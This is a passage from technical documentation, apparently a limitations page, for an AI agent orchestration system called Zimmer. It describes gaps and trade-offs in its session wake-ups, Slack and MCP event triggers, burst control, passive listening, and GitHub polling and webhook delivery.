
The fireability test is narrow on purpose, and the narrowness has a cost of its own. Only a watched
session that is **archived or deleted** counts as unable to transition again. A watched session that
`failed` still counts as live — it can be restarted by hand, and it can still be archived, so a
`session_archived` watcher on it is real — which means a watcher whose watched session failed and
will in fact never be touched again keeps its requester asleep until the deadline backstop fires. If
there is no backstop, nothing wakes it, and the sweep will not either.

`wake_me_up_when_session_changes_state` and `wake_me_up_later` are documented as a pair for exactly
this reason. Two calls, not one.

### The stranded-sleep sweep has a hard visibility ceiling

`StrandedSleepRescue` answers its last two questions — can any of this session's wakes still fire, and is a recurring trigger driving it — in Ruby against the trigger rows, because neither is expressible as a `WHERE` clause. So the sweep cannot ask the database how many stranded sessions exist; it has to walk the candidate set and look.

It walks it in pages, oldest-first, and stops at `MAX_EXAMINED_PER_SWEEP` (1000) candidates. **Past that point it is blind by construction.** The paging is what makes the ceiling high rather than fifty — before it, a single `ORDER BY updated_at LIMIT 50` filled with legitimately sleeping sessions, which do not advance `updated_at` while they sleep and therefore sit at the head of that ordering for as long as they are asleep. A pass that hits the budget with candidates still behind it now says so at WARN, so the ceiling is observable rather than silent, but it is still a ceiling.

There is a second, tighter bound on the other side: `MAX_ACTIONS_PER_SWEEP` (5) rescues per pass, at a five-minute cadence, so the fleet-wide rate is 60 rescues an hour. Each one spends an agent turn, which is why it is deliberately smaller than `StalledStartSweepJob`'s ten. A mass-stranding event is drained over hours rather than in one pass.

Neither number is load-bearing against anything seen in production — the population this sweep exists for is a handful of sessions, not a thousand. They are written down because the failure they bound is the one the sweep was built to end, and a limit nobody has recorded is a limit nobody notices reaching.

### After three rescues Zimmer stops and leaves the session asleep

`StrandedSleepRescue` gives up on a session after `MAX_RESCUES` (3) — a session that has been resumed
three times and gone straight back to `waiting` with nothing armed each time is not a stall more
turns will fix. Giving up writes a `stranded_sleep_abandoned` marker, records the reason on the
session's own timeline, and alerts.

What it does **not** do is move the session anywhere a human will trip over it. There is no
`waiting → needs_input` transition in the state machine, and adding one for a branch that should
almost never run would be a change to the lifecycle made for an edge case. So the session stays in
`waiting`, off the homepage action queue, and the alert is the only thing that reaches a person. Any
ordinary resume or restart clears the marker and puts the session back under the sweep's care.

### A Slack acknowledgement is best-effort, and it stays

A condition's `ack_reaction` (see
[acknowledging a message](/sessions/triggers/#acknowledging-a-message-when-the-trigger-fires)) is tried
once per fire:

- **A failure shows only in the worker's log.** A missing `reactions:write` scope, an emoji the
  workspace does not have, or a rate limit leaves the message without its reaction, and nothing on the
  trigger or the session says so. After a rate limit, the rest of that burst goes without too.
- **A very large burst of MCP events is acknowledged in part.** Zimmer reads back at most 25 messages,
  or 30 seconds' worth, per fire (`McpEvents::SlackMessage`), and reacts only on those.
- **It is not removed.** A passive session that stays silent leaves the reaction on the message.
- **The iPhone app does not show it.** Saving a trigger there keeps the setting. Change it on the web,
  over the API or over MCP.

### During an API outage, Slack gets an hourglass, and only some of the time

While the provider is returning 529 Overloaded, a Slack-spawned session cannot take the model turn
its :eyes: costs. Zimmer covers that gap with its own :hourglass_flowing_sand: on the source message
(see [the outage marker](/sessions/triggers/#when-the-model-is-unreachable-the-outage-marker)).
The marker has gaps of its own:

- **It needs `reactions:write`, and that scope is not verified on this deployment's bot token.**
  Without it every marker settles `add_failed:missing_scope`, the session log says so, and the
  poster sees nothing, as before. The scope is granted in the Slack app's configuration, which is
  not this repository.
- **Claude Code only.** Codex and Pi write API errors and model turns in other shapes. A Slack
  session on either is settled `unsupported_runtime` and never marked.
- **Spawned sessions only.** A trigger that reuses a session hands the new message to a
  conversation that already had its turn, and records no source message on it.
- **It is late by design.** Five minutes from the message, plus up to a minute for the sweep, and it
  shows only once Claude Code has written an API error into the transcript. Claude Code retries
  a 529 several times in-process before it gives up and writes one.
- **A session parked in `needs_input` with no model turn keeps its hourglass** until it is archived
  or fails. That is deliberate, since most such parks resume into the same outage, but a park that
  never resumes leaves the hourglass up until someone archives the session.
- **It reads the stored transcript,** which the poller writes while the process runs. The marker
  can come off up to a minute after the agent's first turn, so for a moment the hourglass and the
  agent's :eyes: can sit side by side.

### A Slack request that cannot be served gets a fixed reply, with gaps

Zimmer replies in the thread of an @mention or DM whose session is out of quota, cut off from the
provider, or failed before the agent answered (see
[the error reply](/sessions/triggers/#when-a-request-cannot-be-served-the-error-reply)). The gaps:

- **Claude Code only.** Codex and Pi sessions are settled `unsupported_runtime` and get no reply.
- **Addressed requests only.** Passive-listening and `new_message` sessions never get one, by design.
  Neither do sessions with no `slack_trigger_event_type`, which a fire records.
- **A crash or timeout mid-post is not retried.** `chat.postMessage` is not idempotent, so a post
  whose answer never came back is recorded `unconfirmed` (or `failed:TransientError`) rather than
  risked twice.
- **The reply is not edited when capacity returns.** It stays in the thread above the agent's own
  answer, saying the request was queued.
- **A session at rest in `needs_input` with no model turn and no park gets nothing.** That is a
  user pause or a similar stop, not an error, so no template fits it.
- **A spot utilization hold is reported as "run out of inference quota".** The spot gate holds a
  low-priority session at its own quota ceiling, which leaves headroom for priority work, so the
  pool is not literally empty. To the person who asked, the effect is the same.

### While Slack is rate-limiting you, Slack triggers fire late

`SlackTriggerPollerJob` is a `total_limit: 1` singleton, so while it runs it *is* Slack polling for
the whole instance. It no longer waits a throttle out on that slot: `SlackService` absorbs only a
short blip in process (`MAX_RETRIES = 3`, backing off 1s, 2s, 4s), and hands anything longer back as
a `TransientError`. The job then reschedules itself — 30s, 60s, 120s, 240s, 480s, or Slack's own
`retry_after` if that is longer — and frees the worker thread meanwhile.

What that fixes is the dropped ticks: the run is no longer parked in a `sleep` rejecting every cron
tick that lands. What it does not fix is the delay. A `last_message_ts` cursor means nothing is
*lost* — the next successful poll still sees the messages — but a trigger can fire minutes after the
message that should have fired it. After five deferrals (about fifteen minutes) the job stops
deferring, alerts, and lets the ordinary cron cadence take over.

A 429 on a re-check of an aged-out thread, hot band or rotation, is the exception: it ends that
poll's aged-out re-checks and does not defer the poll. The next pass runs as a full one and starts
its walk in the channel where the poll yielded, so the skipped threads go first. Under sustained rate
limiting that still costs latency. A reply in an aged-out thread can wait several passes instead of
one, a rotating thread can lose its turn and wait one rotation longer, and every pass, :20 and :40
included, runs as a full one until a full pass gets through its aged-out re-checks without a 429. A
live thread whose parent is still in the last 50 top-level messages is not affected: a 429 there
still defers.

A deferred pass keeps its kind, so a fresh pass deferred at :40 holds the slot through the :00 tick
of the full pass behind it, and that minute's aged-out re-checks wait. The next fresh pass after the
chain lets go runs as a full one if no full pass has started for 2 minutes.

### The Slack poller's fresh pass is not judged by cron freshness

`slack_trigger_poller_fresh` fires at seconds 20 and 40, and no other cron key fires on those
seconds. `CronFreshness` only counts a tick as owed if another key's row has the same fire time, so
every tick this key owes is excused and it never reads stale, even if cron stops enqueuing it. What
that would cost is latency, not messages: the full pass at :00 still polls everything, and
`slack_trigger_poller` is judged like any other key. The Slack poller heartbeat is stamped by both.

Fixed in [#77](https://github.com/tadasant/zimmer/issues/77). The delay above is what that fix traded
the dropped ticks for.

"Nothing is lost" holds only because a cursor advances for work that actually completed, and one path
broke that: a throttled recent-history read degraded to an empty slice, which reads as "quiet
channel", and the sweep advanced its cursors past the messages that slice hid
([#522](https://github.com/tadasant/zimmer/issues/522)). That read raises instead, and every caller
makes it before anything fires — so **a channel whose recent history a poll cannot read is skipped
whole for that poll**, including top-level @mentions it had already fetched. Those fire on the
deferred poll. Later, rather than never.

### The mention that invites the bot can still be missed

The Slack poller [looks back](/sessions/triggers/#a-channel-the-bot-was-just-added-to) when it meets a
channel the bot has just joined, so the @mention that got it invited fires. Four cases remain:

- **No join notice.** The join is read off the channel's own `channel_join` message. A workspace that
  hides join notices gives the poller nothing to tell a new channel from an old one, so it baselines.
- **Nothing polled for 30 minutes after the join**, or the mention came more than 10 minutes before
  the invite. Those are past the window on purpose.
- **A reply in an old thread.** Threads are found through the channel's last 50 top-level messages. An
  inviting mention left in a thread older than that is not seen.
- **An `mcp_event` trigger on its own.** It fires on what the server publishes. Slack sends the
  inviting mention as an `app_mention`, not a `message` event, because the bot was not yet a member
  when it was posted. A server that publishes only `message` events never sees it, and Zimmer has no
  poll of Slack behind that trigger to catch it.

### A reply in an old DM thread can be missed or late when only the poller sees it

The Slack poller finds a DM's threads through its last 50 top-level messages. The first reply to a
message older than that, in a thread the condition has never tracked, is not seen. A tracked thread
that old is re-checked once a minute at best, and one of more than 5 in the same DM waits its turn in the
[rotation](/sessions/triggers/#re-checking-more-threads-than-one-poll-can-afford). Those re-checks share
Slack's `conversations.replies` limit with the channels' and are the first thing dropped under a 429.
A thread with no reply in 45 days stops being re-checked, and a reply the poller reaches more than a
day late is passed over. [Slack Events API
delivery](/sessions/triggers/#slack-events-api-delivery) has none of these gaps: it fires on the reply
whatever the thread's age.

### Coalescing groups a burst within one poll pass, so a burst can straddle a tick

Slack messages that land close together are folded into [one
session](/sessions/triggers/#coalescing-a-burst-of-slack-messages) rather than one each. The grouping
happens inside a single poll pass: `SlackTriggerPollerJob` runs a pass every 20 seconds, and each
pass groups the messages *it* fetched. A burst whose messages fall either side of a pass boundary is
two groups and two sessions — not the seven the defect produced, but not one either. With three
passes a minute, a burst spread across the 60-second window can be split up to three ways.

Closing that would mean either holding a fire back until the channel has been quiet for the window
(which adds up to a poll cycle of latency to every alert, including the lone ones) or folding into a
session that already exists (which means queueing a message onto a session that may be about to
archive — the stranded-queued-message alert is exactly what the original burst was made of). Both
trade a worse failure for a smaller one, so the pass is the unit.

One smaller edge follows from the same choice: a group's prompt names the messages folded into it,
but nothing tells that session a sibling group was coalesced in the pass before it. The router prompt
already asks a session to check the channel for an investigation already under way, which is what
covers it.

### Pushed passive listening depends on Slack answering at the time

An `mcp_event` condition that [serves passive listening](/sessions/triggers/#passive-listening-from-pushed-events)
asks Slack about each message as it arrives, and the poller no longer polls the conditions it covers.
What that costs:

- **An event Slack will not answer for keeps the feed's cursor where it is**, until the event is
  settled or is 24 hours old. The poll brings the same page again, every minute or as often as the server's
  `nextPollMs` allows, and fires the events behind it, and a claim stops any of them firing twice. Only one page is read past a held event, so on
  a server with small pages and no webhook, messages after that page wait. While Slack is down,
  throttling or refusing Zimmer's bot token, all of them wait. A cause that does not clear by itself,
  such as a revoked token, logs an ERROR on each poll.
- **The poller is not a second net.** If the MCP server never publishes a message at all, no other
  path finds it. The feed's own poll covers a lost webhook, not a hole in the server's event log. If
  the server is down, or taken out of the catalog, passive listening stops until it is back. The feed
  then reads as broken on `/health` and is reported after five failed polls and every six hours; the
  poller does not take over. To put it back on the poller, remove the feed's condition.
- **One gap at the switch.** A reply posted before the feed's cursor, in a thread that had scrolled out
  of the channel's last 50 top-level messages and whose turn in the
  [re-check rotation](/sessions/triggers/#re-checking-more-threads-than-one-poll-can-afford) had not
  come by the poller's last pass, is not fired.
- **Each candidate costs two Slack reads or more.** One reads the message back, and one or more look
  for Zimmer in the thread or the channel's last 6 hours. The payload filter, the mention check and
  the claim check run first and cost nothing.
- **A burst split across both paths can start two sessions.** This can only happen while a condition is
  moving from the poller to its feed. Each message still fires once. The Slack webhook has the same
  edge.
- **A passive message held during a burst has a claim with no session until the burst ends.**
  `compare_trigger_fires` lists such a message as a fire with no session until
  [the burst's one session](/sessions/triggers/#what-happens-to-events-during-a-burst) takes it. A
  message `skip_if_pending_session` dropped keeps a claim with no session for good.

### Zimmer's own events are dropped during a burst

[Burst control](/sessions/triggers/#burst-control) holds the Slack messages it starts no session for.
It does not hold `ao_event` fires. A trigger on `session_needs_input`, `session_failed`,
`session_archived` or `account_needs_reauth` that is over its cap starts nothing for the events that
arrive during the burst, and nothing lists them afterwards beyond an info log line. The burst notice
says so. A session's own one-time wake is not affected: it stays armed. Session triggers created over
MCP carry a cap by default, so this applies to them without anyone choosing it.

### Messages held during a burst wait for the whole burst

A Slack message over the cap is answered when the burst ends, not before. A trigger that keeps going
over its cap for three hours holds its messages for three hours, and only the burst notice goes out
meanwhile. They are listed on the trigger page as they arrive. The one session that then takes them is
tied to the first message for Zimmer's own Slack acknowledgements: if that session cannot reach the
model, the outage marker and the error reply go on the first message only.

### Passive listening decides restraint in the prompt, not in the poller

`passive_listen_thread` fires on every new reply in a thread Zimmer has spoken in, and
`passive_listen_channel` — while the channel is inside `CHANNEL_ENGAGEMENT_WINDOW` (6 hours) — on
every new top-level message from an allowed human. The poller cannot tell "any update on that PR?"
from "thanks, that worked": both continue a conversation Zimmer is in, so both spawn a session.
Whether the session then *says* anything is decided entirely by its prompt template, and a template
that isn't written for silence turns passive listening into a session per message.

These bounds apply to a condition the poller polls. One
[fed by MCP events](/sessions/triggers/#passive-listening-from-pushed-events) has none of them, because
it asks Slack about each message instead:

- **Channel engagement is detected from what the poll already fetched** — Zimmer's own *top-level*
  posts among the last `RECENT_HISTORY_LIMIT` (50) messages, remembered per channel in
  `bot_activity_timestamps`. In a channel busy enough that Zimmer's last post falls outside that
  window before it is ever observed, `passive_listen_channel` simply doesn't engage. A reply it left
  inside a thread never counts, by design. `passive_listen_thread` is unaffected by all of this.
- **A thread seen for the first time is clamped to `THREAD_BACKFILL_HORIZON` (24 hours).** It has no
  cursor of its own, so it falls back to the channel's top-level cursor, which in a thread-heavy
  channel can be weeks old. The clamp caps the catch-up at a day — but that day still fires, so a
  passive condition meeting a busy old thread for the first time can spawn several sessions at once,
  bounded only by the trigger's `max_sessions_per_minute` burst cap (above which the rest wait for one
  session between them).
- **A quiet tracked thread can wait several minutes to be noticed.** A thread whose parent has scrolled
  out of the last 50 top-level messages costs a `conversations.replies` call to re-check, so the
  poller spends a fixed budget of `MAX_TRACKED_THREAD_RECHECKS` (20) of them per channel per full
  pass, once a minute (the fresh passes between re-check none of them):
  10 on the most-recently-active threads and 10 rotating through the rest. Everything inside
  `RECHECK_HORIZON` is visited — that is the fix for
  [#518](https://github.com/tadasant/zimmer/issues/518) — but the *first* reply in a thread that had
  gone quiet can sit for up to `ceil((n - 10) / 10)` full passes before Zimmer sees it, which is about 17
  minutes on a channel tracking 172 threads. Once it is seen the thread joins the always-checked
  band, so the rest of the conversation answers at the ordinary one-minute cadence. With
  [Slack Events API delivery](/sessions/triggers/#slack-events-api-delivery) switched on, an
  @mention in such a thread fires as soon as Slack delivers it; passive listening still waits on the
  rotation, because the webhook does not serve it.
- **The budget bounds threads per poll, not Slack calls.** `SlackService.get_thread_replies`
  paginates at 100 until the thread is drained, so a thread carrying more than a page of unfetched
  replies costs more than one call. At the ordinary cadence a thread accrues far under a page between
  visits and the two numbers are the same, but a thread first re-checked across a long gap — a
  deploy, an outage — can cost several. That is the same rate-limit surface
  [#509](https://github.com/tadasant/zimmer/issues/509) and
  [#522](https://github.com/tadasant/zimmer/issues/522) are about, bounded only by how many threads
  are behind at once.
- **Catch-up on a thread met from a stale cursor is dropped, not deferred.** Passive listening clamps
  the oldest reply it will fire on to `THREAD_BACKFILL_HORIZON` (24 hours) — for a thread it has
  never seen *and* for one whose own cursor fell behind across a gap. Without that clamp the first
  re-check of a starved thread replays its whole backlog as a session apiece; with it, replies older
  than a day are passed over silently and the cursor advances past them anyway, so they are gone
  rather than queued. The trade is deliberate: a day-old Slack reply is one nobody is still waiting
  on an answer to, and a burst of sessions answering weeks-old messages is worse than silence.
- **`participating_threads` and `bot_activity_timestamps` grow monotonically** inside the
  condition's `configuration` JSONB, exactly like the `channel_timestamps` and `thread_timestamps`
  hashes they sit beside. Nothing prunes any of the four — and because all four live on the
  *condition*, replacing a condition rather than editing it in place starts from empty bookkeeping
  unless they are copied across by hand. That is not a clean slate: it both replays up to a day of
  thread replies and permanently loses threads whose parent has aged out of recent history. See
  [Triggers](/sessions/triggers/#passive-listening-passive_listen_thread-passive_listen_channel).

### An @mention can fall between `bot_mention` and passive listening

Passive listening refuses any message that mentions the bot, so that a mention inside a participated
thread stops matching two triggers and spawning two sessions on the same text (it did, on every
mention, until it was fixed). The refusal is unconditional: `passive_candidate?` cannot see whether a
`bot_mention` condition would actually catch the message, because the poller processes conditions
independently.

So the mention is dropped by *both* paths when the deployment has no `bot_mention` condition, when
that condition is disabled or scoped to one channel while the passive condition sweeps all of them,
or when the two carry different `allowed_user_ids` (that list is per-condition). The intended shape
is a `bot_mention` condition at least as wide as the passive ones; nothing enforces it. Each drop
logs one `info` line naming the message and the condition that declined it, which is the only signal
you get.

### What comes back to Live Mode is told to the voice model, not proven said

A result is marked said when the assistant next answers the person. Zimmer does not check that the answer
mentions it: on a call the voice model was told to and may not. The result stays on the thread and the
session on the board either way. GPT-Live's own handling of silent context is not something CI can run, so
the tests stop at what the client sends it.

Live Mode hears only the session it started or messaged. A router that starts a worker and archives
comes back as "finished" without the worker's answer, unless the router reported it with `message_parent`;
the worker's own result reaches the router, not Live Mode.

### Zimmer's own MCP events are poll only, and wait for the oldest open write

[What Zimmer's server publishes](/extend/mcp-server/#mcp-events-what-sessions-do-as-events) is served by
`events/poll` and nothing else: no stream and no webhook, so an outside client learns of an event when it
next asks. A parent session does not wait for that: Zimmer hands it the report directly.

The poll serves an event only once every database transaction older than it has finished, so that no
late commit is stepped over. The database server counts transactions for all its databases together, so a
long write anywhere on it holds new events back until it ends. Nothing is lost, only late, and delivery to
a parent is unaffected.

Publishing a report that interrupts its parent (`force_immediate`) is not in one transaction with the
interrupt, which cannot be undone. A crash between the two delivers the report and leaves the event out of
the log. `session.state_changed` is published by a job after the transition; one whose job is lost, during a
deploy for example, is not published later. Waiting on a session is still `wake_me_up_when_session_changes_state`.

### MCP event triggers follow an unmerged draft, with poll and webhook but no push

[`mcp_event` triggers](/sessions/triggers/#mcp_event) implement the poll mode of the MCP Events
extension, SEP-3415, which is still an open draft. Its wire format can change without a release, so
what is built, and against which revision, is recorded on the
[spec pin](/sessions/mcp-events-spec-pin/) page. What this costs:

- **No push.** There is no `events/stream`, because that needs a long-running listener Zimmer does
  not run. Webhook delivery is built (see [Webhook delivery](/sessions/triggers/#webhook-delivery)),
  but every production path is behind Cloudflare Access. It works only once
  `/webhooks/mcp_events/*` has an Access application with a service-token policy (managed in the
  production edge Terraform, outside this repo), and the server sends that token. Without that, the
  server's verification challenge gets the Access login, the subscribe fails, and the condition
  polls: an event fires about a minute after the server has it, and later if the server
  asks for a longer `nextPollMs`.
- **Webhook health is inferred, not proven per event.** A condition counts as `verified` for
  seven hours after a signed request reaches its URL. If the Access policy stops admitting the
  server in that window (a rotated service token, say), deliveries fail without Zimmer seeing
  anything until the next hourly refresh answer reports the failure, or the seven hours run
  out. Until then the condition is polled only every 15 minutes, so its events can arrive up to 15
  minutes late. A quiet subscription loses `verified` after seven hours with no delivery and goes
  back to minute polling, which costs polls, not events.
- **Only challenge-echo verification.** Of the SEP's four ways a server can confirm the endpoint
  wants deliveries, Zimmer answers only the challenge. It publishes no
  `/.well-known/mcp-webhook-receiver.json` and keeps no allowlist with any server.
- **A held push event waits for the catch-up poll.** A delivery that burst control or a pending
  session stops gives its claim back, and the poll fires it, which can be up to 15 minutes later on
  a verified condition.
- **The protocol version is the old one.** The extension is defined for the 2026-07-28 revision and
  its `server/discover`. Zimmer's MCP client still speaks 2025-06-18 and reads the extension off the
  `initialize` result. That works against strad, which answers it there. A server that declares the
  extension only through `server/discover` looks to Zimmer like a server without events.
- **Saving does not ask the server.** An event name the server does not publish, or arguments its
  `inputSchema` refuses, are accepted at save and show up on the first poll as a reported error.
- **No coalescing.** Every event is its own session. A Slack trigger folds a burst from one person
  into one session, but an `mcp_event` trigger on strad's Slack events does not.
- **`compare_trigger_fires` sees 30 days.** It reads `trigger_event_claims`, which
  `InboundEventRetentionJob` deletes after 30 days.

### GitHub is polled, and inbound webhooks need a Cloudflare Access policy

By default, GitHub PR status and comments are polled every 30 seconds per open PR: a 30-second latency
floor and a steady API burn. The `github_label` and `github_issue` trigger conditions are polled too,
once a minute, against GitHub's search API.

Both GitHub trigger condition types can also fire from a GitHub webhook, `POST /webhooks/github`; see
[GitHub webhook delivery](/sessions/triggers/#github-webhook-delivery). It is off by default and needs
the same public ingress as Slack's. With it on, the poller drops to a
[safety check once a day](/sessions/triggers/#the-daily-safety-check) for every repository whose hook
delivers. What that leaves:

- **A lost delivery waits up to a day.** GitHub does not redeliver on its own. A new issue or label
  whose delivery never reached Zimmer (a deploy, an outage, a wrong secret) fires at the next daily
  check. Redelivering it by hand from the hook's *Recent Deliveries* page fires it at once.
- **A lost removal swallows the next add.** If the `unlabeled` delivery is lost and the label goes back
  on before a daily check has noticed it was off, the re-add fires nothing. The label has to come off
  and go on once more.
- **A hook that sends the wrong events looks healthy.** Any verified delivery marks the repository as
  covered, so a hook without **Issues** or **Pull requests** leaves that repository's triggers on the
  daily check alone. `/supervisor/webhook_deliveries` shows which events arrive.
- **A hook that stops working is trusted for 30 days.** Coverage is a delivery in the last 30 days,
  because a quiet repository is not a broken one. Until then its events wait for the daily check. The
  other side of the same rule: a repository with no delivery for 30 days is searched every interval
  until the next one.
- **The per-PR status and comment polling, unless `GITHUB_PR_INGEST_MODE` is on.** Those pollers
  fire no triggers, so `GITHUB_TRIGGER_INGEST_MODE` does not reach them. Their own mode does: see
  [Driven by GitHub's webhook](/operate/background-jobs/#driven-by-githubs-webhook-instead-of-the-clock).
  Even with it on, a covered session is still polled every 10 minutes as a fallback; the daily
  safety check is for triggers only. A PR from a fork
  gets no `check_suite` / `check_run` signal, because GitHub does not name fork PRs on those
  deliveries, so its CI changes wait for the fallback. A conflict caused by a push to a branch other
  than the default (a stacked PR's base) also waits for the fallback. The signature covers the body
  but not the `X-GitHub-Delivery` id, so a captured delivery replayed under fresh ids keeps its
  repository counted as covered after its hook has stopped. That leaves its sessions on the fallback
  cadence instead of the polled one, and announces nothing false. `GITHUB_PR_INGEST_MODE` is not on
  `/health` yet; `/supervisor/github_pr_signals` is the no-shell view of what the webhook has said.
  Nothing measures how often the fallback poll catches a change the webhook did not announce.
- **A mode with no poller behind it.** As for Slack, `webhook` alone is treated as `poll`.
- **A released claim reads as a miss.** A delivery that spawned nothing because of burst control or a
  pending session releases its claim so the poller can fire the event later, and on `/health` that
  later fire counts as a poll claim — a message the webhook did not deliver first, which it did.
- **A switch back to `poll` while a delivery is queued.** The job checks the mode when it runs and
  fires nothing on `poll`, where the poller reads no claims. A delivery that fired just before the
  switch has recorded its key, and that stops a second fire. A process killed between the fire and the
  key leaves only the claim, and the poller can then fire that event again.
- **On `poll`, a re-added label inside the grace window is one event, not two.** A `github_label` key
  is dropped after the removal grace: three consecutive misses, about three minutes, at the one-minute
  default, and two misses (one poll interval) at a slower
  [poll interval](/sessions/triggers/#the-poll-interval). A label taken off and put back inside that
  window fires once. With the webhook on, the `unlabeled` delivery
  [re-arms the label at once](/sessions/triggers/#removing-a-label-re-arms-it), and the re-add fires.
- **The retired `webhook_shadow` mode turns the webhook on.** A deployment still carrying it in
  `GITHUB_TRIGGER_INGEST_MODE` or `GITHUB_PR_INGEST_MODE` is read as `webhook_with_poll_fallback`
  and WARNs once per process at boot, rather than falling back to `poll` the way an unrecognised value
  does. That is deliberate: shadow already accepted deliveries, and `poll` would stop ingesting them
  without a word. Set the mode to `webhook_with_poll_fallback` to silence the WARN.
- **A slower poll interval is slower for everything still on it.** Raising
  `GITHUB_TRIGGER_POLL_INTERVAL_MINUTES` delays every event in a repository without a working hook by up
  to the interval, and the removal grace and degradation pages can only act once per sweep, so at 15
  minutes a removed label takes 15 minutes to register and a stuck search index pages after 15, not 5.
  The windows are floored at two sweeps on purpose (one sweep is the blip they exist to ignore), so
  they are as short as a slow cadence allows, not as short as they are at one minute.
- **The webhook cannot see a change that arrives some other way.** A transferred issue, an issue whose
  excluded label is taken off later, and anything GitHub does not send a webhook for at all, reach a
  condition only at the next daily check.
- **On `poll`, a label claim with no key in the seen-set is released late.** Such a claim is left over
  from a time the webhook was on. The poller releases it once it is older than `INDEX_LAG_GRACE` (30
  minutes), because a younger one may be waiting on GitHub's search index. With the webhook on, the
  `unlabeled` or `closed` delivery releases it, and the daily check does if that was lost.
- **The `/health` claim counts for label conditions are a snapshot, not a day's history.** The
  *Webhook Ingest* panel counts `trigger_event_claims` rows created in the last 24 hours, and a
  label claim is deleted when its event ends — for a `ready to merge` PR, minutes later. So a label
  condition's webhook-vs-poll counts show the events currently in flight rather than everything that
  happened that day, and the "the poller claimed N of M" warning can read zero for a webhook that is
  in fact delivering nothing. `/supervisor/webhook_deliveries` is the durable record to check
  alongside it — a hook configured for **Issues** but not **Pull requests** shows there as no
  `pull_request.*` delivery at all. Keeping the counts as well as the lifetime would need a released
  marker on the row rather than a delete.

Slack's webhook, `POST /webhooks/slack`, takes Slack Events API deliveries and fires Slack triggers from
them a second or two after the message is posted, instead of at the next poll — see
[Slack Events API delivery](/sessions/triggers/#slack-events-api-delivery). It is off by default, and
switching it on in production changes nothing on its own. Slack has to reach the endpoint from the
public internet. On the production host every path sits behind
[Cloudflare Access](/operate/deploying/#optional-cloudflare-edge): a webhook POST gets a 302 to the
Access login, and `/mcp` and `/api/v1/health` get a 401. So an inbound webhook works only once its
path has an Access application whose policy admits the sender, which in practice means the sender
can present an Access service token. A sender Zimmer does not control, like Slack or GitHub, cannot
be made to send one, and no machine path on the domain is an open Bypass. Only the MCP Events
receiver has such a policy planned, because strad, its sender, is our own code and can add the
headers; see [Cloudflare Access on the receiver](/sessions/triggers/#cloudflare-access-on-the-receiver).

What the webhook does not cover yet:

- **The poller keeps running.** `webhook_with_poll_fallback` is the only webhook mode, so switching
  it on buys latency and a path that does not wait behind a stuck poll, and retires none of the
  Slack API calls the poller makes. The mode with no poller behind it arrives with the change that
  deletes `SlackTriggerPollerJob` and its watermarks, which is the decision recorded on
  [#141](https://github.com/tadasant/zimmer/issues/141).
- **Passive listening is not served by it.** Its push path is an `mcp_event` condition: see
  [Passive listening from pushed events](/sessions/triggers/#passive-listening-from-pushed-events).
- **A burst the webhook coalesces reaches the session in pieces.** The first message spawns the
  session; the rest arrive as queued messages, which the session reads after its first turn rather
  than in its first prompt.
- **A burst split between the two paths can become two sessions.** When Slack drops part of a burst
  and the poller fires the rest, or delivers a later message before an earlier one, the parts
  coalesce separately. Nothing fires twice and nothing is lost, but the one-session-per-burst
  promise holds only for a burst that arrives by one path, in order.
- **The health summary is 24 hours wide, and counts claims rather than sessions.** The *Webhook
  Ingest* panel on `/health`, and the same reading in `GET /api/v1/health` and `get_system_health`,
  counts claims by path over a fixed day and judges them by the mode in force when it is read. Poll
  claims made while the webhook was on earlier that day are still counted after it is switched off,
  but no longer warn. A coalesced burst is one claim per message, and a message two conditions match
  is two. Anything finer grained is in `/supervisor/webhook_deliveries` and
  `/supervisor/trigger_event_claims`.

Tracked in [#79](https://github.com/tadasant/zimmer/issues/79); the design is
[#217](https://github.com/tadasant/zimmer/issues/217).

### A `github_issue` trigger can fire itself

`github_issue` conditions match *any* new issue in a watched repo, with no author filter and no
exclusion of issues Zimmer itself opened. An agent fired by such a trigger that files a follow-up
issue in the same repo will fire the trigger again — and so on.

`ao_event` conditions have explicit loop protection (a session whose `metadata["trigger_id"]` is the
trigger never re-fires it); the GitHub conditions have no equivalent, because the loop runs through
GitHub rather than through a session. Until they do, don't point a `github_issue` trigger at a repo
whose triaging agent files issues.

### The GitHub freshness check cannot see a query that matches nothing

`GithubTriggerHealthCheckJob` asks GitHub the poller's own question once an hour and pages when the
answer holds something the poller has been shown for hours and never recorded — a labelled item
missing from a `github_label` condition's seen-set, an issue newer than a `github_issue` condition's
cursor. That catches a condition the poller runs against without landing state, which is the case
the shared liveness heartbeat masks. It cannot catch a condition whose search returns **nothing**: a
label renamed in the repo, a repo the token lost access to (GitHub's search silently omits it rather
than erroring), a scope edited into emptiness. Those return nothing to the poller and nothing to the
probe alike, and a condition with no matching items is indistinguishable from a quiet one. Confirming
that each watched label still exists in each watched repo would need a different request shape
(`gh api repos/{repo}/labels/{label}`), and is not done.

It also cannot see a stalled `github_label` item that is still active. The label probe narrows to
items not updated in the last three hours, because seen-set membership alone cannot tell a stall
from a label added a minute ago — but `updated_at` moves on *any* activity (a comment, a push,
another label), so an item that carries the watched label and keeps being worked on is excluded
until it goes quiet for three hours. Both gaps fail quiet: they miss a stall, they never invent one.

### A `github_issue` trigger misses an issue indexed more than 30 minutes late

GitHub's search index is eventually consistent and unordered. `GithubTriggerPollerJob` re-queries a
30-minute window behind its cursor (`INDEX_LAG_GRACE`) so that an issue indexed *after* a newer one
is still picked up. Observed lag is on the order of seconds, so the window is generous — but an issue
that takes longer than that to appear in the search index falls behind the window and is never fired.
There is no reconciliation pass to catch it.

`github_label` conditions are immune to this: they compare against current state, not a cursor, so a
late-indexed item simply fires on whichever tick it first appears.

### On `poll`, a label taken off and put back within the removal grace fires once

A `github_label` condition re-fires when its label is removed and added again, but only if Zimmer
saw the removal. With the webhook on, GitHub's `unlabeled` delivery reports it at once, however short
the gap. On `poll` the poller is the only witness, and it sees a removal only as an absence: three
misses at the one-minute default, and two sweeps (15 to 30 minutes) at a fifteen-minute
[poll interval](/sessions/triggers/#the-poll-interval). A label put back before that reads as never
having left, so the re-add fires nothing. The poller does not read issue timelines to catch it: that
is an API call per labelled item per tick, to recover a case the webhook already covers.

Narrower gaps remain with the webhook on:

- An `unlabeled` delivery GitHub never sends, or one Zimmer cannot accept, falls back to the grace
  above.
- For 5 minutes after a removal the poller leaves that item and label to the webhook
  (`TriggerCondition::GITHUB_LABEL_REMOVAL_HOLD`). Any re-add the webhook does not turn into a
  session in that time waits for the hold to end before the poller fires it. That covers a lost
  `labeled` delivery, a webhook fire that spawned nothing (burst control, a pending session, a
  dropped follow-up, a raise), and a `labeled` delivery processed *before* the `unlabeled` one that
  preceded it.
- The removal is ordered against the re-add's claim by the delivery's `updated_at`, which GitHub
  stamps in whole seconds, against Zimmer's clock. A label added and removed inside the same second,
